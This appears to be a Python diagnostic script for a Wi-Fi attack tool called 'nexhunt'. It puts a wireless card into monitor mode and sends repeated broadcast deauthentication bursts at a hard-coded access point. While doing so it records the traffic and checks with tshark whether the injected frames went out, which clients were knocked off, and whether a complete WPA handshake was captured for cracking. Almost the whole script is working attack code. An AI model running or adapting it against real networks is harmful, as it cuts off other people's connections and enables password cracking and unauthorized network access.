import os, time, tempfile, shutil, subprocess
from importlib.machinery import SourceFileLoader
nx = SourceFileLoader("nexhunt", "/usr/local/bin/nexhunt").load_module()

CYPHER = "62:10:d2:93:fc:37"
nx._apply_phone_timezone()
nx.monitor_on()
nx.ensure_monitor(6)
print("monitor=%s on ch6" % nx.monitor_state())

scratch = tempfile.mkdtemp(prefix="nexhunt_diag_")
raw = os.path.join(scratch, "d.pcap")
p = subprocess.Popen(["tcpdump", "-i", "wlan0", "-U", "-Z", "root", "-w", raw],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
time.sleep(1)
for i in range(6):
    try:
        n = nx.deauth(CYPHER, nx.BROADCAST, count=32)
        print("deauth burst %d: deauth() returned sent=%d" % (i + 1, n))
    except Exception as e:
        print("deauth burst %d ERROR: %r" % (i + 1, e))
    time.sleep(2.5)
nx._stop_proc(p)

out = os.path.join(scratch, "d_rt.pcap")
nx.convert(raw, out)

def T(flt, fields):
    return nx._tshark(out, flt, fields)

total = T("", ["-e", "frame.number"])
print("\ntotal frames captured on ch6: %d" % len(total))

# 1) clients exchanging data with cypher (are the 2 devices on this channel?)
clients = set()
for ln in T("wlan.addr==%s && wlan.fc.type==2" % CYPHER, ["-e", "wlan.sa", "-e", "wlan.da"]):
    for m in ln.split("\t"):
        m = m.strip().lower()
        if m and m != CYPHER.lower() and m != "ff:ff:ff:ff:ff:ff":
            clients.add(m)
print("clients seen with cypher on ch6: %s" % (clients or "NONE"))

# 2) did our injected deauths hit the air? (self-capture of subtype 0x000c)
deauths = T("wlan.fc.type_subtype==0x000c", ["-e", "wlan.sa", "-e", "wlan.da"])
print("deauth frames present in capture: %d  (0 => injection NOT transmitting)" % len(deauths))
for d in deauths[:4]:
    print("    %s" % d)

# 3) any EAPOL at all, and which handshake messages?
eapol = T("eapol", ["-e", "wlan.bssid", "-e", "wlan_rsna_eapol.keydes.msgnr"])
print("EAPOL frames: %d" % len(eapol))
msgnrs = nx.parse_eapol_msgnrs(eapol).get(CYPHER, set())
print("cypher EAPOL msg numbers: %s  complete=%s" % (sorted(msgnrs), nx.eapol_complete(msgnrs)))

shutil.rmtree(scratch, ignore_errors=True)
print("done")
